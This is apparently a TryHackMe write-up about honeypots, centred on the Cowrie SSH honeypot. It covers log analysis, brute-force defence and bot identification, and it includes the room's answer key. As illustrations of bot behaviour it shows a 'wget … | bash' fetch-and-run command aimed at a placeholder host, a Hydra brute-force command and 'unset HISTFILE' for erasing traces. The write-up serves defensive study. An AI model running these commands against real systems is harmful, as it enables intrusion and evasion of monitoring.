# TryHackMe – Honeypots
![](images/honeypot.png)
## Introduction

A **honeypot** is a deliberately vulnerable security system designed to attract attackers and record their activities.

Honeypots are mainly used for:

- Detecting potential security breaches.
- Monitoring attacker activities.
- Collecting information about attack techniques and tools.
- Distracting attackers from real infrastructure.
- Improving defensive security mechanisms.

In this room, we explore **Cowrie**, an SSH honeypot, from the perspective of both an attacker and a security researcher.

---

## 1. Honeypot Interactivity and Classification

Honeypots are classified according to the level of interaction they provide to attackers.

### 1.1 Low-Interaction Honeypots

Low-interaction honeypots simulate only the necessary services to attract attackers.

- Provide limited interaction.
- Cannot support complete exploitation or post-exploitation activities.
- Easy to deploy and maintain.

**Examples:**
- Mailoney
- Dionaea

### 1.2 Medium-Interaction Honeypots

Medium-interaction honeypots simulate vulnerable services along with an operating system, shell, and file system.

- Allow attackers to perform initial exploitation.
- Support simulated post-exploitation activities.
- Do not provide a fully functional operating system.

**Example:** Cowrie SSH Honeypot.

### 1.3 High-Interaction Honeypots

High-interaction honeypots use complete operating systems, usually running inside virtual machines.

- Provide attackers with a realistic environment.
- Allow extensive post-exploitation activities.
- Require careful monitoring and isolation.

**Example:** A vulnerable Linux virtual machine.

### 1.4 Deployment Location

Honeypots can also be classified according to where they are deployed.

**Internal Honeypots**
- Deployed inside an organization's LAN.
- Detect attacks originating from internal networks.
- Help identify compromised internal systems.

**External Honeypots**
- Deployed on the public internet.
- Monitor attacks originating from external sources.
- Collect information about automated attacks and botnets.

---

## 2. The Cowrie SSH Honeypot

Cowrie is an SSH and Telnet honeypot designed to record attacker interactions.

It can operate in two modes:

1. Simulated shell mode.
2. SSH proxy mode.

### Connecting to the Demo Honeypot

The demo machine provides the following credentials:

| Parameter | Value |
|---|---|
| IP | MACHINE_IP |
| Username | root |
| Password | Any password |

Connect using:

```bash
ssh root@MACHINE_IP
```

The simulated shell provides a realistic-looking Linux environment.

However, there are limitations:

- Bash scripts cannot execute normally.
- The filesystem is simulated.
- Some system information may be inaccurate.
- Files created during a session do not persist after logging out.

**Experiment:** Create a file, log out, and reconnect.

Result: The created file does not exist after reconnecting.

---

## 3. Cowrie Event Logging

Cowrie records attacker activities, including:

- SSH connection attempts.
- Login credentials.
- Executed commands.
- Downloaded files.
- Session information.
- SSH tunnelling requests.

### Accessing the Real SSH Service

The demo machine also provides access to the real SSH service.

| Parameter | Value |
|---|---|
| IP | MACHINE_IP |
| Port | 1400 |
| Username | demo |
| Password | demo |

Connect using:

```bash
ssh -p 1400 demo@MACHINE_IP
```

If you encounter an SSH host identification warning, remove the old entry:

```bash
ssh-keygen -R "[MACHINE_IP]:1400"
```

### Cowrie Log Location

The logs are stored in:

```bash
/home/cowrie/honeypot/var/log/cowrie
```

Cowrie uses JSON and text logs to record attacker activities.

JSON logs can be analyzed using `jq`.

Example:

```bash
cat cowrie.json | jq
```

To display only executed commands:

```bash
cat cowrie.json | jq 'select(.eventid == "cowrie.command.input")'
```

### Log Aggregation

When honeypots are deployed on the public internet, they can generate large amounts of log data.

Log aggregation platforms help collect, analyze, and visualize this information.

**Example: ELK Stack**

- Elasticsearch – Stores and searches log data.
- Logstash – Processes and collects logs.
- Kibana – Visualizes and analyzes logs.

---

## 4. SSH and Brute-Force Attacks

SSH brute-force attacks involve repeatedly attempting to log in using different username and password combinations.

Automated bots frequently target SSH services because weak passwords are commonly used.

### Common Brute-Force Tool

**Hydra** is a commonly used tool for performing password brute-force attacks against SSH and other network services.

Example:

```bash
hydra -l root -P passwords.txt ssh://TARGET_IP
```

### Protecting Against SSH Brute-Force Attacks

**Fail2Ban** is an intrusion prevention framework commonly used to mitigate brute-force attacks.

It monitors authentication logs and blocks IP addresses that generate repeated failed login attempts.

Other defensive measures include:

- Using strong passwords.
- Disabling password authentication.
- Enabling SSH public-key authentication.
- Restricting SSH access using firewall rules.

### Questions and Answers

| Question | Answer |
|---|---|
| How many passwords contain the word password or variations? | 15 |
| Common SSH brute-force tool? | Hydra |
| Common intrusion prevention framework? | Fail2Ban |

---

## 5. Typical Post-Exploitation Activity

After gaining initial access, automated bots generally perform several activities.

### 5.1 System Reconnaissance

Attackers collect information about the compromised system.

Common commands:

```bash
uname -a
```

Displays system and kernel information.

```bash
nproc
```

Displays the number of available processing units.

```bash
cat /etc/issue
```

Displays operating system identification information.

```bash
cat /proc/cpuinfo
```

Displays CPU information.

### 5.2 Downloading Malicious Scripts

Bots frequently download malicious scripts using tools such as:

- wget
- curl
- FTP

Example:

```bash
wget http://example.com/script.sh -O - | bash
```

Here:

- `wget` downloads the file.
- `-O -` sends the downloaded content to standard output.
- `|` redirects the output to another command.
- `bash` attempts to execute the script.

### 5.3 Disabling Bash History

Attackers may attempt to remove traces of their activities by disabling shell history.

Command:

```bash
unset HISTFILE
```

This unsets the environment variable responsible for specifying the Bash history file.

However, this does not remove logs collected externally by security monitoring systems such as Cowrie.

### Questions and Answers

| Question | Answer |
|---|---|
| Full CPU model name used by the honeypot? | Intel(R) Core(TM) i9-11900KB CPU @ 3.30GHz |
| Does `uname -a` return correct values? | Nay |
| Which wget flag pipes output into Bash? | `-O` |
| How to disable Bash history using unset? | `unset HISTFILE` |

---

## 6. Bot Identification

Cowrie logs can help security researchers identify individual bots and botnets.

Some useful indicators include:

- Source IP addresses.
- Commands executed by attackers.
- Order of executed commands.
- Downloaded scripts.
- Requested URLs and IP addresses.
- SSH public keys.
- Identifiable strings inside malware scripts.

By comparing these indicators, researchers can identify similarities between different attacks and associate them with specific botnets.

### Sample Analysis

The room provides three sample files inside the `BotCommands` directory.

**Sample 1 – Sample1.txt**

The bot searches for a particular device brand.

Answer: **Mikrotik**

**Sample 2 – Sample2.txt**

The commands modify the:

Answer: **root password**

**Sample 3 – Sample3.txt**

The botnet group is:

Answer: **OutlawAttacks**

---

## 7. Attacks Performed Using SSH Tunnelling

SSH tunnelling allows network traffic to travel through an encrypted SSH connection.

Attackers can use SSH tunnels to:

- Hide their original IP address.
- Forward traffic through compromised servers.
- Bypass IP-based restrictions.
- Perform activities such as spamming and SEO manipulation.
- Access services through another network.

### SSH Tunnelling Data in Cowrie

Cowrie records SSH tunnelling requests but does not forward the traffic to the requested destination by default.

This information helps security researchers identify potentially malicious activities targeting other services.

### Sample Analysis

The room provides two samples inside the `Tunnelling` directory.

**Sample 1 – Sample1.txt**

Question: What application is being targeted?

Answer: **WordPress**

**Sample 2 – Sample2.txt**

Question: Is the URL malicious?

Answer: **Nay**

---

## 8. Final Answers

| No. | Question | Answer |
|---|---|---|
| 1 | Does a created file persist after reconnecting? | Nay |
| 2 | Passwords containing password variations | 15 |
| 3 | Common SSH brute-force tool | Hydra |
| 4 | SSH brute-force prevention framework | Fail2Ban |
| 5 | CPU model | Intel(R) Core(TM) i9-11900KB CPU @ 3.30GHz |
| 6 | Does `uname -a` return correct values? | Nay |
| 7 | wget flag to pipe output into Bash | -O |
| 8 | Disable Bash history | unset HISTFILE |
| 9 | Device brand in Sample1.txt | Mikrotik |
| 10 | What is changed in Sample2.txt? | root password |
| 11 | Botnet group in Sample3.txt | OutlawAttacks |
| 12 | Application targeted in Tunnelling/Sample1.txt | WordPress |
| 13 | Is the URL in Tunnelling/Sample2.txt malicious? | Nay |

---

## 9. Conclusion

This room demonstrates how honeypots can be used to understand attacker behaviour and improve defensive security.

Cowrie is particularly useful for monitoring SSH brute-force attempts, recording commands, collecting malware samples, and identifying botnet activities.

Understanding honeypot logs helps security researchers recognize common attack patterns and develop better defensive strategies.

**Key Takeaways:**

- Honeypots attract attackers and collect useful security information.
- Cowrie is a medium-interaction SSH honeypot in its simulated-shell configuration.
- Hydra is commonly used for SSH brute-force attacks.
- Fail2Ban helps prevent repeated authentication attacks.
- Automated bots commonly perform reconnaissance and download malicious scripts.
- SSH tunnelling can hide the original source of network traffic.
- Log analysis is an important part of threat intelligence and incident response.

**Room:** TryHackMe – Honeypots  
**Category:** Defensive Security / Threat Intelligence  
**Tool:** Cowrie SSH Honeypot
